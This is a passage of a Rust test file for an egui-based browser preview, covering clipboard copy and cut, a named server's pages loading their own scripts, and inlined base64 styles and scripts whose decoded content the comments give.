    let end = Instant::now() + Duration::from_secs(10);
    let all = |left: &[String]| {
        let to = |path: &str| left.iter().any(|line| line.contains(path));
        to("/fetch") && to("/window")
    };
    while !all(&net.left()) {
        assert!(Instant::now() < end, "{:?}", net.left());
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// What a page copies or cuts goes to the computer's clipboard: the browser that draws it has one of
/// its own.
#[test]
fn a_page_copies_to_the_computers_clipboard() {
    let site = "<!doctype html><title>site</title><textarea>some words</textarea><script>\
        const field = document.querySelector('textarea'); field.focus();\
        field.setSelectionRange(0, 4); field.oninput = () => { document.title = field.value; };\
        document.title = 'ready'; </script>";
    let net = Net::new(&[("/site.html", "text/html", site)], &[]);
    let ctx = egui::Context::default();
    let preview = net.browser_in(&ctx, 1.0);
    preview.open(1, Some(net.address("/site.html")));
    wait(&preview, "site", |tab| tab.title == "ready");
    let copied = || {
        ctx.output(|output| {
            let texts = output.commands.iter().filter_map(|command| match command {
                egui::OutputCommand::CopyText(text) => Some(text.clone()),
                _ => None,
            });
            texts.collect::<Vec<_>>()
        })
    };
    for (key, code, virtual_key, count) in [("c", "KeyC", 67, 1), ("x", "KeyX", 88, 2)] {
        for pressed in [true, false] {
            let stroke = KeyStroke {
                key: key.into(),
                code: code.into(),
                virtual_key,
                text: None,
                pressed,
                repeat: false,
                modifiers: 2,
            };
            preview.key(1, stroke);
        }
        let end = Instant::now() + Duration::from_secs(20);
        while copied().len() < count {
            assert!(Instant::now() < end, "{key}: {:?}", copied());
            std::thread::sleep(Duration::from_millis(10));
        }
    }
    assert_eq!(copied(), ["some", "some"]);
}

/// A server on another machine, over plain HTTP: its pages load their files as those of this one do.
#[test]
fn a_page_of_a_named_server_loads_its_files() {
    let page = "<!doctype html><title>opened</title><script src='own.js'></script>";
    let mut net = Net::new(
        &[
            ("/api/assets/t/page.html", "text/html", page),
            (
                "/api/assets/t/own.js",
                "text/javascript",
                "document.title = 'own'",
            ),
        ],
        &[],
    );
    net.name = "desk.test";
    let preview = net.browser();
    preview.open_render(1, net.address("/api/assets/t/page.html"));
    wait(&preview, "file of the page", |tab| tab.title == "own");
}

/// The server puts in an agent's page the styles and scripts that lay beside it.
#[test]
fn a_page_has_the_files_the_server_put_in_it() {
    // `body { color: red }`, then `document.title = getComputedStyle(document.body).color`.
    let page = "<!doctype html><title>opened</title>\
        <link rel='stylesheet' href='data:text/css;base64,Ym9keSB7IGNvbG9yOiByZWQgfQ=='><body>\
        <script src='data:text/javascript;base64,\
        ZG9jdW1lbnQudGl0bGUgPSBnZXRDb21wdXRlZFN0eWxlKGRvY3VtZW50LmJvZHkpLmNvbG9y'></script>";
    let net = Net::new(&[("/api/assets/t/page.html", "text/html", page)], &[]);
    let preview = net.browser();
    preview.open_render(1, net.address("/api/assets/t/page.html"));
    let styled = |tab: &TabState| tab.title == "rgb(255, 0, 0)";
    wait(&preview, "styled page", styled);
}
